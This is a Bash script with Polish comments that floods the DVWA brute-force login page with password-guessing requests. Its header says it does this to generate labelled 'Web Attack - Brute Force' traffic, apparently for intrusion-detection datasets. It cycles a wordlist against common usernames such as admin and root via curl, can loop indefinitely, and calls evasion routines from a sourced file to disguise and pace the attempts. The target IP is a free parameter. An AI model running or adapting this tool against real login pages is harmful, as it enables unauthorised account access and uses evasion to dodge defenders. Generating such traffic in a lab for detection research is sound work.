#!/usr/bin/env bash
#
# Generator ruchu brute force (klasa "Web Attack - Brute Force") przeciw
# modułowi DVWA /vulnerabilities/brute/. Zamiast hydry używamy curl-a:
# nie potrzebujemy logiki łamania hasła, tylko wzorca ruchu (serii prób
# logowania). Curl daje pełną kontrolę nad liczbą żądań i nie ma problemów
# z parsowaniem nagłówka Cookie (dwukropek psuł format http-get-form hydry).
#
# Użycie: bash brute_flood.sh <IP_OFIARY> "<COOKIE_DVWA>" [WORDLIST]
set -uo pipefail

TARGET="${1:?Podaj IP ofiary}"
COOKIE="${2:-security=low; PHPSESSID=CHANGEME}"
WORDLIST="${3:-/tmp/wordlist_small.txt}"
BASE="http://$TARGET/vulnerabilities/brute/"
DELAY="${DELAY:-0}"
pause() { [ "$DELAY" = "0" ] || sleep "$(awk -v d="$DELAY" -v r="$RANDOM" 'BEGIN{print d*(0.5+r/32767)}')"; }
pick() { local a=("$@"); echo "${a[RANDOM % ${#a[@]}]}"; }
source "$(dirname "$0")/evasion.sh"

USERS=("admin" "administrator" "root" "user" "test" "guest" "operator"
       "Admin" "admin'" "sysadmin" "dvwa" "webmaster")
[ "$SHORT" = "1" ] && USERS=("admin")

[ -s "$WORDLIST" ] || { echo "[BRUTE] BLAD: brak slownika $WORDLIST"; exit 1; }

echo "[BRUTE] Proby logowania <user>:<haslo> na $BASE ($(wc -l < "$WORDLIST") hasel, ${#USERS[@]} loginow)"
n=0
LOOP="${LOOP:-0}"
while :; do
while IFS= read -r pass; do
  [ -n "$pass" ] || continue
  curl -s -G "$BASE" \
    --data-urlencode "username=$(pick "${USERS[@]}")" \
    --data-urlencode "password=$pass" \
    --data-urlencode "Login=Login" \
    -H "Cookie: $COOKIE" >/dev/null
  n=$((n+1)); ev_camo "$TARGET" "$COOKIE"; ev_pause
done < "$WORDLIST"
[ "$LOOP" = "1" ] || break
done
echo "[BRUTE] Wyslano $n prob logowania."
